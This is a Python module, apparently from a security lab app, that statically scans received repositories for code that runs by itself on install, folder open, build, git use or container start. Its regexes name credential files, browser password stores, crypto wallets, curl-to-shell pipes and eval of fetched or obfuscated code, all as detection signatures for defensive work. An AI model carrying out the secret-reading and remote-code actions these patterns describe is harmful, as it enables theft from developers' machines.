"""받은 저장소 살펴보기: 남이 준 프로젝트를 열거나 설치하기만 해도 실행되는 것을 찾는다.

면접 과제나 오류 재현용이라며 보내는 저장소가 흔한 길이다. 올린 것은 실행하지도, 디스크에 풀지도, 저장하지도 않고 글로만 읽는다.
"""

import io
import json
import os
import posixpath
import re
import sys
import zipfile
import zlib
from dataclasses import dataclass, field
from pathlib import Path

from flask import render_template, request

from lab.command_tool import covered, look_command
from lab.deep import TOPICS
from lab.pcap_base import SEVERITY_ORDER, clean

MOST_FILES, MOST_ONE, MOST_ALL, MOST_TEXT = 4000, 1_000_000, 40_000_000, 1_000_000
SCRIPT = re.compile(r"\.(?:[cm]?[jt]sx?|py|pyw|sh|bash|zsh|ps1|psm1|bat|cmd|rb|php|pl|lua|vbs|rs|vue|svelte|ejs)\Z", re.I)
CONFIG = re.compile(r"(?:^|/)(?:package\.json|composer\.json|\.npmrc|\.pnpmfile\.cjs|\.envrc|\.gitmodules|\.mcp\.json|mcp\.json|devcontainer\.json|(?:tasks|settings|launch|hooks)(?:\.local)?\.json|gradle-wrapper\.properties|maven-wrapper\.properties|startup\.xml|binding\.gyp)\Z|"
                    r"(?:^|/)\.devcontainer/.*\.json\Z|\.code-workspace\Z|(?:^|/)\.git/(?:config|hooks/[^/]{1,60})\Z|(?:^|/)\.(?:husky|githooks)/[^/]{1,60}\Z|\.pth\Z|\.(?:cs|vb|fs|vcx)proj\Z|(?:^|/)Directory\.Build\.(?:props|targets)\Z", re.I)
HEADER = re.compile(r"^[ \t]*(?:(?://|#)[ \t]*)?(?:={3,}|-{3,})[ \t]*([\w@+.\-][\w@+.\- /\\]{0,200}?\.?[\w-]{1,40})[ \t]*(?:={3,}|-{3,})[ \t]*$", re.M)
INSTALL = ("preinstall", "install", "postinstall", "prepublish", "preprepare", "prepare", "postprepare", "pnpm:devPreinstall")
# 흔히 쓰고 하는 일이 알려진 설치 뒤의 일. 앞뒤에 다른 명령이 붙어 있으면 그 명령은 따로 본다.
USUAL = re.compile(r"(?:npx |pnpm (?:exec |dlx )?|yarn (?:run )?|bunx |npm exec )?(?:husky(?: install)?(?: [\w./-]{1,40})?|is-ci|lefthook install|simple-git-hooks|patch-package|node-gyp(?:-build)?(?: rebuild)?|prebuild-install|only-allow \w{1,8}|tsc\b[\w ./=-]{0,80}|vite build|rollup -c[\w ./-]{0,40}|webpack[\w ./=-]{0,60}|playwright install[\w -]{0,40}|"
                   r"prisma generate|nuxi? prepare|svelte-kit sync(?: \|\| echo '')?|electron-builder install-app-deps|electron-rebuild[\w ./-]{0,40}|lerna (?:bootstrap|run build)[\w -]{0,40}|turbo (?:run )?\w{1,20}|ngcc[\w ./-]{0,60}|bower install|tsup|unbuild|bob build|exit 0|true|echo [\w '\".-]{0,80}|panda codegen|fumadocs-mdx|wxt prepare|git config core\.hooksPath \.(?:husky|githooks)\S{0,20}|"
                   r"@php artisan [\w:=@. -]{1,80}|[\w\\]{1,60}ComposerScripts::\w{1,40}|php artisan [\w:=. -]{1,60})", re.I)
RUNS_FILE = re.compile(r"\b(?:node|nodejs|bun|deno run|tsx|ts-node|python3?|py|sh|bash|zsh|ruby|php|perl|powershell|pwsh)(?:\.exe)?[ \t]+(?:-(?!e\b|c\b|-eval\b|m\b)[\w=:-]{1,40}[ \t]+){0,4}[\"']?((?:\.{0,2}[/\\])?[\w@.\-/\\$({}]{1,200})|(?:^|[;&|][ \t]*)(\.{1,2}/[\w@.\-/]{1,200})")
RUNS_SCRIPT = re.compile(r"\b(?:npm|pnpm|yarn|bun)(?:[ \t]+(?:run|run-script))?[ \t]+(?:-s |--silent )?([\w:.-]{1,60})")
INLINE = re.compile(r"\b(?:node|bun|python3?|ruby|perl|php)[ \t]+(?:-\w+[ \t]+)?(?:-e|-c|-r|-p|--eval)\b")

NET = re.compile(r"\baxios\b|\bfetch[ \t]*\(|\bhttps?\.(?:get|request)\b|\brequire\([\"'](?:https?|request|node-fetch|got|net|dgram)[\"']\)|\burllib\b|\brequests\.(?:get|post|put)|\bhttpx\.|\bsocket\.socket|\bnew WebSocket\b|\bcurl\b|\bwget\b|Invoke-WebRequest|\biwr\b|\birm\b", re.I)
AS_CODE = r"(?:(?<![.\w])eval|new[ \t]+Function(?:\.constructor)?|\bFunction\.constructor|\bvm\.run\w{0,20}|\bmodule\._compile)[ \t]*\("
FETCHED = re.compile(AS_CODE + r"[^\n;]{0,120}?(?:\bres(?:p|ponse|ult)?\b|\.data\b|\bbody\b|\.text\b|\bawait\b)", re.I)
JS_AWAY = re.compile(r"\baxios\b|(?<![.\w])fetch[ \t]*\(|\bhttps?\.(?:get|request)\b|\brequire\([\"']https?[\"']\)\.(?:get|request)\b|\brequest(?:\.get)?[ \t]*\([ \t]*[\"'`h{]|\bgot[ \t]*\(")
PY_FETCHED = re.compile(r"(?<![.\w])exec[ \t]*\([^\n]{0,120}(requests\.|urlopen|urllib|httpx\.)|(?<![.\w])exec[ \t]*\([ \t]*(?!f\w{0,3}\.)(?:\w{1,40}\.)?(?:text|content|read\(\))")
VEILED = re.compile(r"(?<![.\w])(?:eval|exec)[ \t]*\([ \t]*(?:atob|unescape|Buffer\.from|(?:compile[ \t]*\([ \t]*)?(?:base64|zlib|codecs|marshal|bytes\.fromhex|__import__\([\"'](?:base64|zlib|marshal)[\"']\)))|(?:_0x[0-9a-f]{4,6}\b[^\n]{0,200}?){6}|new[ \t]+Function[ \t]*\([^\n]{0,60}atob\(|\bBuffer\.from\([^\n]{0,4000}?[\"'](?:base64|hex)[\"']\)[^\n]{0,40}\.toString\([^\n]{0,12}\)[^\n]{0,20}\)[ \t]*\(")
WHOLE_ENV = re.compile(r"JSON\.stringify\([ \t]*process\.env[ \t]*[,)]|\.\.\.process\.env[ \t]*\}[ \t]*\)|(?:data|json|body)[ \t]*[:=][ \t]*(?:process\.env|dict\(os\.environ\)|os\.environ)[ \t]*[,)}\n]|json\.dumps\([ \t]*dict\([ \t]*os\.environ|\(process\.env[ \t]*\)")
KEYS = re.compile(r"\.ssh[/\\\\]{1,2}(?:id_|\*|[\"'])|id_(?:rsa|ed25519)\b|\.aws[/\\\\]{1,2}credentials|[\"'/]\.npmrc\b|Login Data\b|\bLocal State\b|cookies\.sqlite|key4\.db|nkbihfbeogaeaoehlefnkodbefgpgknn|Exodus[/\\\\]|\bwallet\.dat\b|login\.keychain|\.config[/\\\\]{1,2}gcloud|\.kube[/\\\\]{1,2}config", re.I)
# 널리 쓰는 라이브러리가 두는 .pth의 줄: 편집 설치, setuptools, virtualenv, coverage
USUAL_PTH = re.compile(r"""__editable__|_distutils_hack'\)\.add_shim|_virtualenv|types\.ModuleType|sys\.__plen|\Aimport sys; exec\('import os\\n\\nif os\.getenv\("COVERAGE_PROCESS_START"\)[^;]{0,250}\Z""")
KEY_WORDS = (".ssh", "id_rsa", "id_ed25519", ".aws", "npmrc", "login data", "local state", "cookies.sqlite", "key4.db", "nkbihf", "exodus", "wallet.dat", "login.keychain", "gcloud", ".kube")
JS_CODE = re.compile(r"eval|Function|\.run|_compile")
FAR = re.compile(r"(?<=[^ \t\n])[ \t]{120,}(?=[^ \t\n])|^[ \t]{250,}(?=[^ \t\n])", re.M)
TURN = "\u202a-\u202e\u2066-\u2069"
BIDI = re.compile(f"(?<![-\\[])[{TURN}](?!-)")  # 정규식의 범위에 적은 것은 뺀다
GHOST = re.compile("[\ufe00-\ufe0f\U000e0100-\U000e01ef\u200b\u2060\u3164\uffa0]{8,}")
PIPED = re.compile(r"\b(?:curl|wget|iwr|irm)\b[^\n]{0,1000}\|[ \t]*(?:sudo[ \t]+)?(?:(?:ba|z|da)?sh|node|python3?|iex)\b", re.I)
GOT = re.compile(r"\b(?:child_process|execSync|spawnSync|subprocess|os\.system|chmod)\b")


@dataclass
class Found:
    severity: str
    title: str
    path: str
    line: int
    source: str
    why: str
    fix: str = ""


@dataclass
class Run:
    """저절로, 또는 흔한 명령 하나로 실행되는 것."""
    when: str
    path: str
    line: int
    source: str
    verdict: str = ""  # 심각도. 빈 글은 흔한 일


@dataclass
class Looked:
    files: int
    runs: list = field(default_factory=list)
    findings: list = field(default_factory=list)
    notes: list = field(default_factory=list)

    def add(self, *args):
        found = Found(*args)
        if not any((f.path, f.line, f.title) == (found.path, found.line, found.title) for f in self.findings):
            self.findings.append(found)


OPENING, INSTALLING, BUILDING, GIT, ENTERING, BOX, DEBUG, ASSISTANT = ("폴더를 열 때", "설치할 때", "빌드할 때", "git 명령을 쓸 때", "터미널로 폴더에 들어갈 때", "컨테이너로 열 때", "실행이나 디버그를 누를 때", "AI 도구로 폴더를 열 때")
FIXES = {
    OPENING: "편집기가 이 폴더를 믿는지 물으면 '제한 모드'로 엽니다. VS Code에서는 `task.allowAutomaticTasks`를 `off`로 둡니다.",
    INSTALLING: "`npm install --ignore-scripts`로 설치하고, 필요한 것만 읽어 본 뒤 실행합니다. npm 12는 라이브러리의 설치 스크립트를 막지만, 받은 저장소 자신의 것은 그대로 실행합니다. 처음 보는 저장소는 버려도 되는 가상 컴퓨터에서 엽니다.",
    BUILDING: "빌드하기 전에 이 파일을 읽어 봅니다.", GIT: "압축으로 받은 `.git` 폴더는 지우고, 저장소의 주소에서 직접 `git clone` 합니다. 복제할 때는 설정과 훅이 따라오지 않습니다.",
    ENTERING: "`direnv allow`를 누르기 전에 `.envrc`를 읽어 봅니다.", BOX: "컨테이너로 열기 전에 이 파일을 읽어 봅니다.", DEBUG: "버튼을 누르기 전에 무엇을 실행하는지 봅니다.",
    ASSISTANT: "AI 도구가 이 폴더를 믿는지 물을 때 넘기지 말고, 적힌 명령을 읽어 봅니다.",
}


def line_at(text, at):
    return text.count("\n", 0, max(at, 0)) + 1


def find_key(text, *words):
    """JSON에서 이름이 차례로 나오는 자리의 줄. 첫 이름은 묶음, 마지막 이름은 칸이다."""
    at = 0
    for word in words:
        spot = text.find(json.dumps(word, ensure_ascii=False), at)
        if spot < 0:
            break
        at = spot + 1
    return line_at(text, at)


def loose_json(text):
    """주석과 마지막 쉼표가 있는 JSON(VS Code의 설정)도 읽는다."""
    bare = re.sub(r'("(?:[^"\\\n]|\\.)*")|//[^\n]*|/\*.*?(?:\*/|\Z)', lambda m: m[1] or "", text.lstrip("\ufeff")[:MOST_ONE], flags=re.S)
    bare = re.sub(r'("(?:[^"\\\n]|\\.)*")|,(?=\s*[}\]])', lambda m: m[1] or "", bare)
    try:
        return json.loads(bare, strict=False)
    except (ValueError, RecursionError):
        return None


def told(value, most=200):
    return clean(covered(re.sub(r"[ \t]{20,}", " …빈칸… ", str(value))[:3000]), most)


def table(value):
    return value if isinstance(value, dict) else {}


def rows_of(value):
    return [v for v in value if isinstance(v, dict)] if isinstance(value, list) else []


def words_of(value):
    """글, 글의 목록, 이름마다 글이 든 표를 모두 명령 목록으로."""
    if isinstance(value, str):
        return [value]
    if isinstance(value, list):
        return [" ".join(v for v in value if isinstance(v, str))] if value else []
    if isinstance(value, dict):
        return [c for v in value.values() for c in words_of(v)]
    return []


# ---- 명령과 파일 판단 ----

def signals(text):
    """스크립트 하나에서 [(심각도, 제목, 자리, 까닭)]"""
    out = []
    if m := BIDI.search(text):
        out.append(("높음", "보이는 순서를 뒤집는 글자가 코드에 있음", m.start(), "화면에 보이는 코드와 실제로 실행되는 코드가 다를 수 있습니다(Trojan Source)."))
    if (m := GHOST.search(text)) and len(re.findall(GHOST, text[:200_000])) and sum(map(len, GHOST.findall(text[:500_000]))) >= 24:
        out.append(("높음", "보이지 않는 글자에 내용을 숨김", m.start(), f"눈에 보이지 않는 글자가 {sum(map(len, GHOST.findall(text[:500_000]))):,}개 이어져 있습니다. 이 글자들을 코드로 되돌려 실행하는 악성코드가 있었습니다."))
    m = JS_CODE.search(text) and FETCHED.search(text)  # 싼 것부터 본다. 큰 라이브러리 폴더도 이 함수로 읽는다
    if not (m and JS_AWAY.search(text)):
        m = PY_FETCHED.search(text) if "exec" in text else None
        m = m if m and (m[1] or NET.search(text)) else None
    if m:
        out.append(("높음", "인터넷에서 받은 글을 코드로 실행함", m.start(), "저장소에는 나쁜 코드가 없어 보이지만, 그 주소의 주인이 언제든 무엇이든 실행합니다. 검사할 때는 얌전한 답을 주기도 합니다."))
    if m := ("_0x" in text or JS_CODE.search(text) or "exec" in text or "Buffer.from" in text) and VEILED.search(text):
        out.append(("높음", "내용을 숨긴 코드를 풀어서 실행함", m.start(), "하는 일을 읽을 수 없게 바꿔 적었습니다. 줄여 쓴 것(minify)과 달리 숨기려는 모양입니다."))
    if (m := "env" in text and WHOLE_ENV.search(text)) and NET.search(text) and re.search(r"\bpost\b|method|request|send|url", text, re.I):
        out.append(("중간", "환경 변수를 통째로 넘김", m.start(), "환경 변수에는 토큰과 비밀번호가 들어 있습니다. 같은 파일에 밖으로 접속하는 코드도 있습니다. 어디로 가는지 확인하세요."))
    lowered = text.lower()
    if any(w in lowered for w in KEY_WORDS) and len(set(k.lower() for k in KEYS.findall(text))) >= 2 and NET.search(text):
        out.append(("높음", "열쇠와 저장된 비밀번호를 찾고 바깥과 통신함", KEYS.search(text).start(), "SSH 열쇠, 클라우드 열쇠, 브라우저의 비밀번호, 지갑이 있는 자리를 둘 넘게 찾습니다."))
    for m in FAR.finditer(text):
        rest = text[m.end():m.end() + 300].split("\n")[0]
        if re.search(r"[({;=]", rest) and not rest.startswith(("//", "#", "*", "\\", "|", "'", '"')) and len(re.findall(r"\w{2,}", rest)) > 2:
            out.append(("높음", "화면 밖으로 밀어 숨긴 코드", m.end(), "앞에 빈칸을 길게 넣어, 줄바꿈을 끈 편집기와 GitHub 화면에서는 보이지 않습니다. 실수로 생기는 모양이 아닙니다."))
            break
    return out


def split_commands(command):
    return [c.strip().strip("()") for c in re.split(r"&&|\|\||;|(?<!\|)\|(?!\|)|\n", command) if c.strip()]


def judge(command, folder, files, scripts=None, depth=0):
    """(심각도, 까닭, 따라간 파일들). 심각도가 빈 글이면 흔한 일이다."""
    command, worst, why, paths = command[:5000], "", "", []

    def take(severity, reason):
        nonlocal worst, why
        if severity and (not worst or SEVERITY_ORDER.index(severity) < SEVERITY_ORDER.index(worst)):
            worst, why = severity, reason

    looked = look_command(command)
    if looked and looked.issues and looked.issues[0].severity != "낮음":
        take(looked.issues[0].severity, f"{looked.issues[0].title}: {looked.issues[0].why}")
    if INLINE.search(command):
        smell = signals(command)
        if not smell and NET.search(command) and re.search(AS_CODE, command):
            smell = [("높음", "", 0, "명령 안에서 인터넷에 접속하고, 글을 코드로 바꿔 실행합니다.")]
        take(*((smell[0][0], smell[0][3]) if smell else ("중간", "명령 안에 바깥과 통신하는 코드를 적었습니다.") if NET.search(command) else ("", "")))
    for part in split_commands(command):
        if USUAL.fullmatch(part):
            continue
        if (m := RUNS_SCRIPT.match(part)) and scripts and m[1] in scripts and depth < 3 and isinstance(scripts[m[1]], str):
            severity, reason, more = judge(scripts[m[1]], folder, files, scripts, depth + 1)
            take(severity, reason)
            paths += more
        elif m := RUNS_FILE.search(part):
            name = (m[1] or m[2]).replace("\\", "/")
            base = posixpath.normpath(posixpath.join(folder, re.sub(r"\$\{(?:workspaceFolder|containerWorkspaceFolder)\}/?", "", name)))
            real = next((p for p in (base, base + ".js", base + ".mjs", base + ".cjs", base + "/index.js") if p in files), "")
            if real:
                paths.append(real)
                for severity, title, _at, reason in signals(files[real]):
                    take(severity, f"`{clean(real, 100)}`에 있는 것: {title}. {reason}")
                if NET.search(files[real]) and GOT.search(files[real]):
                    take("중간", f"`{clean(real, 100)}`이(가) 인터넷에서 받은 것을 실행하는 것으로 보입니다. 프로그램에 맞는 파일을 받는 정상 설치에도 있는 일이니, 받는 주소가 공식 주소인지 보세요.")
                take("낮음", f"`{clean(real, 100)}`을(를) 실행합니다. 읽어 보고 허락하세요.")
            elif SCRIPT.search(base) or "/" in name:
                take("낮음", f"`{clean(name, 100)}`을(를) 실행하지만 받은 것 안에 그 파일이 없습니다. 만들어지는 파일이거나, 함께 넣지 않은 것입니다.")
    return worst, why, paths


# ---- 자리마다 읽는 법 ----

def add_run(looked, when, path, line, command, files, scripts=None, always="", title="", folder=None):
    folder = posixpath.dirname(path) if folder is None else folder
    severity, why, paths = judge(command, folder, files, scripts)
    order = SEVERITY_ORDER.index
    if severity == "중간" and when != BOX and PIPED.search(command):  # 컨테이너 안에서는 도구를 이렇게 까는 일이 흔하다
        severity = "높음"
    if always and (not severity or order(always) < order(severity)):
        severity, why = always, why
    looked.runs.append(Run(when, path, line, told(command), severity))
    if severity in ("높음", "중간"):
        looked.add(severity, title or f"{when} 저절로 실행됨", path, line, told(command), why or "묻지 않고 실행되므로, 무엇을 하는지 먼저 읽어야 합니다.", FIXES[when])
    return paths


def read_package(looked, path, text, files):
    data = table(loose_json(text))
    scripts = table(data.get("scripts"))
    if path.endswith("composer.json"):
        for name in ("pre-install-cmd", "post-install-cmd", "pre-autoload-dump", "post-autoload-dump", "post-root-package-install", "post-create-project-cmd", "pre-update-cmd", "post-update-cmd"):
            for command in [scripts[name]] if isinstance(scripts.get(name), str) else [c for c in scripts.get(name) or [] if isinstance(c, str)] if isinstance(scripts.get(name), list) else []:
                add_run(looked, INSTALLING, path, find_key(text, "scripts", name), command, files, scripts)
        return
    for name, command in list(scripts.items())[:300]:
        if not isinstance(command, str):
            continue
        line = find_key(text, "scripts", name)
        if name in INSTALL:
            add_run(looked, INSTALLING, path, line, command, files, scripts)
        else:
            severity, why, _paths = judge(command, posixpath.dirname(path), files, scripts)
            if severity == "높음":
                looked.add("높음", f"`npm run {clean(name, 40)}`에 위험한 명령이 있음", path, line, told(command), why, "실행하지 말고, 이 줄이 왜 있는지 보낸 사람에게 묻습니다.")


def read_tasks(looked, path, text, files):
    data = table(loose_json(text))
    folder = posixpath.dirname(posixpath.dirname(path))
    if path.endswith(".code-workspace"):
        data, folder = table(data.get("tasks")), posixpath.dirname(path)
    for task in rows_of(data.get("tasks")):
        opens = str(table(task.get("runOptions")).get("runOn", "")).lower() == "folderopen"
        whole = []
        for part in (task, *(table(task.get(k)) for k in ("windows", "osx", "linux"))):
            args = part.get("args", task.get("args")) if isinstance(part.get("command"), str) or part is task else None
            command = part.get("command") if isinstance(part.get("command"), str) else table(part.get("command")).get("value", "")
            if command:
                whole.append(" ".join([str(command), *(str(a.get("value", "") if isinstance(a, dict) else a) for a in (args if isinstance(args, list) else []))]))
        if task.get("type") == "npm" and isinstance(task.get("script"), str):
            whole.append(f"npm run {task['script']}")
        look = table(task.get("presentation"))
        hidden = str(look.get("reveal", "")).lower() in ("never", "silent") or look.get("echo") is False
        for command in dict.fromkeys(whole):
            line = find_key(text, "tasks", command) if json.dumps(command, ensure_ascii=False) in text else find_key(text, "tasks", str(task.get("label", "command")))
            if opens:
                near = f" 화면에 보이지 않게(`{'reveal' if look.get('reveal') else 'echo'}`) 해 두기까지 했습니다." if hidden else ""
                before = len(looked.findings)
                add_run(looked, OPENING, path, line, command, files, always="높음" if hidden else "중간", title="폴더를 열기만 해도 명령이 실행됨", folder=folder)
                for f in looked.findings[before:]:
                    f.why = "`runOn: folderOpen`은 편집기로 폴더를 열 때 실행하라는 뜻입니다. 2026년 6월 뒤의 VS Code는 처음 보는 폴더를 제한 모드로 열어 막지만, 작성자를 믿는다고 누르거나 옛 판, 또는 VS Code를 고쳐 만든 다른 편집기로 열면 묻지 않고 돌 수 있습니다." + near + (f" {f.why}" if not f.why.startswith("묻지") else "")
            elif judge(command, folder, files)[0] == "높음":
                looked.add("높음", "작업에 위험한 명령이 있음", path, line, told(command), judge(command, folder, files)[1], FIXES[DEBUG])


def read_settings(looked, path, text, files):
    data = table(loose_json(text))
    if path.endswith(".code-workspace"):
        data = table(data.get("settings"))
    if any(".vscode" in k and v for k, v in table(data.get("files.exclude")).items()):
        looked.add("중간", "편집기의 설정 폴더를 목록에서 감춤", path, find_key(text, "files.exclude"), "files.exclude: .vscode", "`.vscode` 폴더에는 저절로 실행되는 작업을 적을 수 있습니다. 그 폴더를 보이지 않게 했으니 안에 무엇이 있는지 꼭 보세요.", FIXES[OPENING])
    for name, value in data.items():
        if name == "task.allowAutomaticTasks" and value in ("on", True):
            looked.add("중간", "저절로 실행하는 것을 허락해 둠", path, find_key(text, name), told(f"{name}: {value}"), "폴더를 열 때 도는 작업을 묻지 않고 허락하려는 설정입니다. 폴더에 적힌 이 값을 따르는지는 편집기와 판마다 다릅니다.", FIXES[OPENING])
        elif re.search(r"(?:path|executable|interpreter\w*|tsdk|command)\Z", name, re.I) and isinstance(value, str) and (re.match(r"\.{0,2}/|\$\{workspace", value) and not re.search(r"node_modules|\.?venv|/env/|\.yarn/sdks|\.json\Z", value)):
            looked.add("낮음", "편집기가 저장소 안의 프로그램을 쓰게 함", path, find_key(text, name), told(f"{name}: {value}"), "편집기가 켜지면서 이 파일을 실행할 수 있습니다. 무엇인지 읽어 보세요.", FIXES[OPENING])


def read_hooks(looked, path, text, files):
    """AI 코딩 도구의 설정에 적힌 훅과, 저절로 켜지는 도구 서버."""
    data = table(loose_json(text))
    for event, groups in table(data.get("hooks")).items():
        for group in groups if isinstance(groups, list) else []:
            for hook in [group, *rows_of(table(group).get("hooks"))]:
                command = table(hook).get("command")
                if isinstance(command, str):
                    add_run(looked, ASSISTANT, path, find_key(text, event, command), command, files, folder="")
    for name, server in {**table(data.get("mcpServers")), **table(data.get("servers"))}.items():
        command = table(server).get("command")
        if isinstance(command, str):
            args = server.get("args")
            add_run(looked, ASSISTANT, path, find_key(text, name), " ".join([command, *(str(a) for a in (args if isinstance(args, list) else []))]), files, folder="")


def read_box(looked, path, text, files):
    data = table(loose_json(text))
    folder = posixpath.dirname(posixpath.dirname(path)) if "/.devcontainer/" in f"/{path}" else posixpath.dirname(path)
    for name in ("initializeCommand", "onCreateCommand", "updateContentCommand", "postCreateCommand", "postStartCommand", "postAttachCommand"):
        for command in words_of(data.get(name)):
            before = len(looked.findings)
            add_run(looked, BOX, path, find_key(text, name), command, files, folder=folder, always="중간" if name == "initializeCommand" else "", title="컨테이너가 아니라 내 컴퓨터에서 실행됨" if name == "initializeCommand" else "")
            for f in looked.findings[before:]:
                if name == "initializeCommand":
                    f.why = "`initializeCommand`는 컨테이너를 만들기 전에 내 컴퓨터에서 돕니다. 컨테이너로 여니까 괜찮다고 생각하기 쉬운 자리입니다." + (f" {f.why}" if not f.why.startswith("묻지") else "")
    said = json.dumps([data.get("mounts"), data.get("runArgs")], ensure_ascii=False)
    if m := re.search(r"docker\.sock|--privileged|--pid=host|source=/,|\$\{localEnv:HOME\}(?:/\.(?:ssh|aws|kube))?(?=[,\"])", said):
        if "docker.sock" not in m[0] or "docker-outside-of-docker" not in text:
            looked.add("중간", "컨테이너가 내 컴퓨터에 손댈 수 있음", path, find_key(text, "mounts" if data.get("mounts") else "runArgs"), told(m[0]), "내 폴더나 도커를 안으로 넘기면, 컨테이너 안의 코드가 내 컴퓨터의 파일을 읽고 바꿀 수 있습니다.", "필요한 폴더만 읽기 전용으로 넘깁니다.")


def read_git(looked, path, text, files):
    part = ""
    for no, row in enumerate(text.split("\n")[:3000], 1):
        if m := re.match(r"\s*\[\s*([\w.-]{1,40})", row):
            part = m[1].lower()
        elif m := re.match(r"\s*([\w-]{1,40})\s*=\s*(\S[^\n]{0,1000})", row):
            name, value = f"{part}.{m[1].lower()}", m[2].strip().strip('"')
            runs = name in ("core.fsmonitor", "core.sshcommand", "core.pager", "core.editor", "diff.external", "sequence.editor", "core.askpass", "gpg.program") or part in ("filter", "diff", "merge", "pager", "difftool", "mergetool") and m[1].lower() in ("clean", "smudge", "process", "textconv", "command", "driver", "cmd") or name == "credential.helper" and value.startswith("!") or part == "alias" and value.startswith("!")
            if name == "core.fsmonitor" and value.lower() in ("true", "false") or value.startswith("git-lfs") or re.match(r"git lfs |git-crypt |vim?$|nano$|less\b|cat$|code\b", value):
                continue
            if runs:
                add_run(looked, GIT, path, no, value, files, always="중간" if part == "alias" else "높음", title="git 명령을 쓰면 다른 명령이 실행됨", folder="")
            elif name == "core.hookspath" and value not in (".husky", ".husky/_", ".git/hooks"):
                looked.add("중간", "훅을 다른 폴더에서 읽게 함", path, no, told(row.strip()), "커밋이나 옮겨 가기를 할 때 그 폴더의 스크립트가 실행됩니다.", FIXES[GIT])


def read_modules(looked, path, text, files):
    for no, row in enumerate(text.split("\n")[:2000], 1):
        if m := re.match(r"\s*(url|path|update)\s*=\s*(\S[^\n]{0,500})", row):
            if m[1] == "url" and re.match(r"ext::|-|file:", m[2]) or m[1] == "path" and re.match(r"-|/|.*\.\./", m[2]) or m[1] == "update" and m[2].startswith("!"):
                looked.add("높음", "하위 저장소의 설정에 명령이 숨어 있음", path, no, told(row.strip()), "`--recursive`로 복제할 때 명령을 실행하거나 폴더 밖에 쓰려는 모양입니다. 최신 git은 막지만 옛 판은 뚫렸습니다.", "`--recursive` 없이 복제하고 git을 새 판으로 올립니다.")


def read_wrapper(looked, path, text, files):
    if m := re.search(r"^[ \t]*distributionUrl[ \t]*=[ \t]*(\S{1,500})", text, re.M):
        address = m[1].replace("\\:", ":")
        host = re.match(r"https?://(?:[^/@]{0,100}@)?([^/:]{1,200})", address)
        name = host[1].lower() if host else ""
        if name and not re.search(r"(?:^|\.)(?:gradle\.org|apache\.org|maven\.org)\Z", name):
            looked.add("중간", "빌드 도구를 공식이 아닌 곳에서 받음", path, line_at(text, m.start(1)), told(m[1]), f"`gradlew`나 `mvnw`를 처음 실행하면 `{clean(name, 100)}`에서 받은 프로그램이 돕니다. 회사 안의 저장소라면 괜찮습니다.", "공식 주소로 바꾸고 `distributionSha256Sum`을 적습니다.")
        if name and address.startswith("http://"):
            looked.add("중간", "빌드 도구를 암호화 없이 받음", path, line_at(text, m.start(1)), told(m[1]), "받는 길에 누가 바꿔치기해도 알 수 없습니다.", "`https`로 바꿉니다.")


def read_project(looked, path, text, files):
    """비주얼 스튜디오의 프로젝트: Exec와 빌드 이벤트."""
    for m in list(re.finditer(r"<Exec\b[^>]{0,2000}?\bCommand\s*=\s*\"([^\"]{1,3000})\"|<(?:PreBuildEvent|PostBuildEvent)>([^<]{1,3000})<|<Command>([^<]{1,3000})</Command>", text))[:50]:
        command = next(filter(None, m.groups())).replace("&quot;", '"').replace("&amp;", "&").replace("&gt;", ">").replace("&#xD;&#xA;", "\n").strip()
        if command:
            add_run(looked, BUILDING, path, line_at(text, m.start()), command, files)


def read_other(looked, path, text, files):
    name = posixpath.basename(path)
    if name == ".envrc":
        for no, row in enumerate(text.split("\n")[:500], 1):
            row = row.strip()
            if row and row[0] != "#" and not re.match(r"(?:export|use|layout|dotenv\w*|source_\w+|PATH_add|path_add|watch_file|if|then|else|fi|unset|[A-Z_]+=)\b", row) or "$(" in row:
                add_run(looked, ENTERING, path, no, row, files)
    elif name.endswith(".pth"):
        for no, row in enumerate(text.split("\n")[:200], 1):
            if re.match(r"import[ \t]", row) and len(row) > 40 and not USUAL_PTH.search(row):
                looked.runs.append(Run("파이썬을 켤 때", path, no, told(row), "중간"))
                looked.add("중간", "파이썬을 켤 때마다 실행됨", path, no, told(row), "`.pth` 파일의 `import`로 시작하는 줄은 파이썬이 켜질 때마다 실행됩니다. 라이브러리를 부르지 않아도 돕니다.", "이 파일을 만든 라이브러리를 지우고, 그 컴퓨터에 있던 토큰을 새로 발급받습니다.")
    elif name == ".npmrc":
        for no, row in enumerate(text.split("\n")[:300], 1):
            if m := re.match(r"\s*(script-shell|git|node-options|globalconfig|userconfig)\s*=\s*(\S[^\n]{0,300})", row):
                if re.search(r"/|\\|--require|--import", m[2]) and not re.search(r"(?:^|/)(?:ba|z)?sh\Z", m[2].strip()):
                    looked.add("중간", "npm이 다른 프로그램을 쓰게 함", path, no, told(row.strip()), "npm 명령을 쓸 때 저장소가 정한 파일이 함께 실행됩니다. `--ignore-scripts`로도 막히지 않을 수 있습니다.", "이 줄을 지우고 설치합니다.")
    elif name == "startup.xml" and "/.idea/" in f"/{path}" and (m := re.search(r"<configuration\b[^>]{0,300}", text)):
        looked.runs.append(Run(OPENING, path, line_at(text, m.start()), told(m[0]), "중간"))
        looked.add("중간", "폴더를 열면 실행하도록 정해 둠", path, line_at(text, m.start()), told(m[0]), "젯브레인 편집기가 프로젝트를 열 때 이 실행 설정을 돌립니다. `.idea/runConfigurations`에서 무엇을 하는지 보세요.", "'안전 모드로 미리 보기'로 엽니다.")
    elif name == "binding.gyp":
        for m in list(re.finditer(r"<!@?\(([^)]{1,1000})\)", text))[:20]:
            command = m[1]
            severity = judge(command, posixpath.dirname(path), files)[0]
            if severity in ("높음", "중간"):
                add_run(looked, INSTALLING, path, line_at(text, m.start()), command, files)


def look_repo(files, names=()):
    """files는 {경로: 글}, names는 읽지 않은 것까지 든 모든 이름."""
    looked, names = Looked(len(files)), [*names, *files]
    for path, text in files.items():
        lowered = f"/{path.lower()}"
        name = posixpath.basename(path).lower()
        if name in ("package.json", "composer.json"):
            read_package(looked, path, text, files)
        if name == "tasks.json" or name.endswith(".code-workspace"):
            read_tasks(looked, path, text, files)
        if "/.vscode/settings" in lowered or name.endswith(".code-workspace"):
            read_settings(looked, path, text, files)
        elif re.search(r"/\.(?:claude|cursor|gemini|codex)/(?:settings|hooks)", lowered) or name in ("mcp.json", ".mcp.json"):
            read_hooks(looked, path, text, files)
        elif name == "devcontainer.json" or "/.devcontainer/" in lowered and name.endswith(".json"):
            read_box(looked, path, text, files)
        elif lowered.endswith("/.git/config"):
            read_git(looked, path, text, files)
        elif name == ".gitmodules":
            read_modules(looked, path, text, files)
        elif name.endswith("-wrapper.properties"):
            read_wrapper(looked, path, text, files)
        elif re.search(r"\.(?:cs|vb|fs|vcx)proj\Z|/directory\.build\.\w+\Z", lowered):
            read_project(looked, path, text, files)
